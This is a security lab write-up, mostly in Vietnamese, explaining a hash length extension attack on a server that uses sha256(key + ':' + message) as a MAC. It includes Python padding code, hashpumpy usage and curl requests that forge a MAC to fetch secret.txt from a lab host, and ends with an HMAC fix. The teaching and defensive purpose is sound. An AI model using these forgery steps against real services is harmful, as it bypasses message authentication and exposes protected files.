# Hash Length Extension Attack — Detailed Lab Explanation

## Mục tiêu

* Hiểu và thực hành cuộc tấn công **Hash Length Extension** trên SHA‑256 khi server sử dụng `sha256(secret || message)` (ở bài lab: `sha256(key + ':' + message)`).
* Thực hiện 3 bước chính: tạo MAC hợp lệ, xây dựng padding, tạo yêu cầu giả mạo để tải `secret.txt`.
* Viết kết luận và đề xuất mitigation (HMAC).

---

## Tóm tắt ngắn gọn (1 dòng)

Cho `mac = SHA256(key || ':' || message)`, attacker có thể mở rộng `message` bằng cách thêm `padding || appended` và tính `mac'` hợp lệ mà không cần biết `key` (đối với cấu trúc Merkle–Damgård như SHA‑256).

---

## Chuẩn bị môi trường (như lab)

* Server Flask chạy trong container (địa chỉ lab: `http://10.9.0.80/`).
* File `LabHome/key.txt` chứa cặp `uid:key` (ví dụ `1001:123456`) — lab thường cung cấp key.
* 2 cách tấn công:

  1. **Bạn biết key**: trực tiếp tính `new_mac = SHA256(key + ':' + (orig_msg || padding || append))`.
  2. **Bạn không biết key**: dùng `hashpumpy` hoặc tính trạng thái trung gian từ `orig_mac` để tiếp tục, thử nhiều `keylen` nếu cần.

---

## Chi tiết các bước (có thể copy/paste chạy trong VM)

### 1) Tạo message gốc và MAC (Task 1)

* Message gốc (ví dụ):

```
myname=attacker&uid=1001&lstcmd=1
```

* Nếu biết key (`123456`), compute:

```py
import hashlib
key = "123456"
message = "myname=attacker&uid=1001&lstcmd=1"
mac = hashlib.sha256((key + ":" + message).encode('utf-8','surrogateescape')).hexdigest()
```

* Gửi:

```
curl "http://10.9.0.80/?myname=attacker&uid=1001&lstcmd=1&mac=<mac>"
```

Kết quả: server trả `Yes, your MAC is valid` và danh sách file.

---

### 2) Tính padding SHA‑256 (Task 2)

* Luật padding SHA‑256: thêm byte `0x80`, thêm `0x00` nhiều lần sao cho `((len_in_bits + padding_bits) % 512) == 448`, rồi thêm 8 byte big-endian biểu diễn `len_in_bits` ban đầu.
* **Quan trọng**: `len_in_bits` ở đây = (len(`key + ':' + message`)) \* 8 — server hash phần `key + ':' + message`, nên padding phải căn theo payload có chứa key.

Ví dụ script Python (tự động):

```py
payload = (key + ":" + message).encode('utf-8','surrogateescape')
ml_bits = len(payload) * 8
padding = b'\x80'
while ((len(payload) + len(padding)) * 8) % 512 != 448:
    padding += b'\x00'
padding += ml_bits.to_bytes(8, 'big')
```

Result: padding hex ví dụ: `80 00 ... 00 00 01 40` (vì 40 bytes -> 320 bits -> `0x140`).

---

### 3) Xây dựng forged message & compute new MAC (Task 3)

* forged\_message\_bytes = `orig_msg_bytes + padding + appended_bytes`
* Nếu biết key, compute trực tiếp:

```
new_mac = SHA256( (key + ':').encode() + forged_message_bytes )
```

* Nếu không biết key, dùng `hashpumpy`:

```
new_mac, new_msg = hashpump(orig_mac, orig_msg, append, guessed_keylen)
```

* **Percent-encode** `forged_message_bytes` để chèn vào query string (vì padding chứa byte không in): `urllib.parse.quote_from_bytes(forged_message_bytes, safe='=&')`.
* Gửi `curl "http://10.9.0.80/?<forged_query>&mac=<new_mac>"`.
* Nếu thành công server trả `Yes, your MAC is valid` và nội dung `secret.txt`.

---

## Ví dụ thực thi (từ lab của bạn)

* `orig_msg = myname=attacker&uid=1001&lstcmd=1`.
* `key = "123456"` (độ dài 6 bytes).
* `len(payload) = 40` bytes -> `ml_bits = 320 (0x140)`.
* padding hex: `80 00 ... 00 00 01 40`.
* `new_mac` (ví dụ từ script): `ba40e13d633e10164e27ae51db5a2032651fbe03f2ea8b6a5e1c9427185f2c41`.
* forged query sample (percent-encoded padding between orig\_msg và \&download):

```
myname=attacker&uid=1001&lstcmd=1%80%00...%01%40&download=secret.txt
```

* Curl:

```
curl "http://10.9.0.80/?<forged_query>&mac=<new_mac>"
```

---

## Tại sao attack hoạt động — nguyên lý ngắn

* SHA‑256 là hàm Merkle–Damgård: biết digest cho một message (và kích thước message) cho phép attacker tiếp tục quá trình hashing cho phần dữ liệu kề tiếp.
* Server dùng `sha256(secret || message)` nên attacker có thể giả lập trạng thái nội bộ tương ứng và nối thêm `append`.

---

## Công cụ & note môi trường

* `hashpumpy` (tiện cho trường hợp không biết key). Nếu pip không được phép system-wide (PEP‑668), tạo virtualenv: `python3 -m venv venv; . venv/bin/activate; pip install hashpumpy requests`.
* Khi dùng `requests` trong Python, chú ý timeout và xử lý HTML.
* Nếu server dùng HMAC, length extension sẽ **không** hoạt động.

---

## Mitigation (vá lỗi)

* Sử dụng HMAC-SHA256 thay vì `sha256(key + ':' + message)`.
* So sánh mac bằng `hmac.compare_digest` để tránh timing attacks.

Patch ví dụ (lab `lab.py`):

```py
import hmac, hashlib
real_mac = hmac.new(key.encode('utf-8'), msg=message.encode('utf-8','surrogateescape'), digestmod=hashlib.sha256).hexdigest()
if not hmac.compare_digest(mac, real_mac):
    return False
return True
```

---

## Output artefacts bạn nên chụp cho báo cáo

* Screenshot terminal showing `curl` and server response (đã lưu `/mnt/data/lenext_lab_screenshot.png`).
* Dòng lệnh đã chạy và output `orig_mac` + `new_mac`.
* Hex của padding, và forged query (percent-encoded).
* Trước/và sau vá (HMAC) — chứng minh forged request không còn hiệu lực.

---

## Bullet points để làm mindmap

* **Problem**: insecure MAC construction (`sha256(key||message)`).
* **Property**: Merkle–Damgård, vulnerable to length-extension.
* **Prereq**: attacker has valid (message, mac) pair or knows key.
* **Core steps**: get pair → compute padding → append data → compute new\_mac → send forged request.
* **Tools**: hashpumpy, Python hashlib, curl, requests.
* **Mitigation**: use HMAC, compare\_digest.
* **Testing**: reproduce with known key; validate with unknown-key via hashpumpy; patch and verify attack fails.

---

## Short checklist (for lab hand-in)

* [ ] show orig request + mac (Task 1)
* [ ] show computed padding (Task 2)
* [ ] show forged request + new mac and proof of secret retrieval (Task 3)
* [ ] patch server to use HMAC and show forged request fails (Task 4)

---

## References

* Lab PDF: *Crypto\_Hash\_Length\_Ext.pdf* (lab instructions). fileciteturn1file0
* Merkle–Damgård construction and length extension (textbooks / RFCs).

*Document end.*

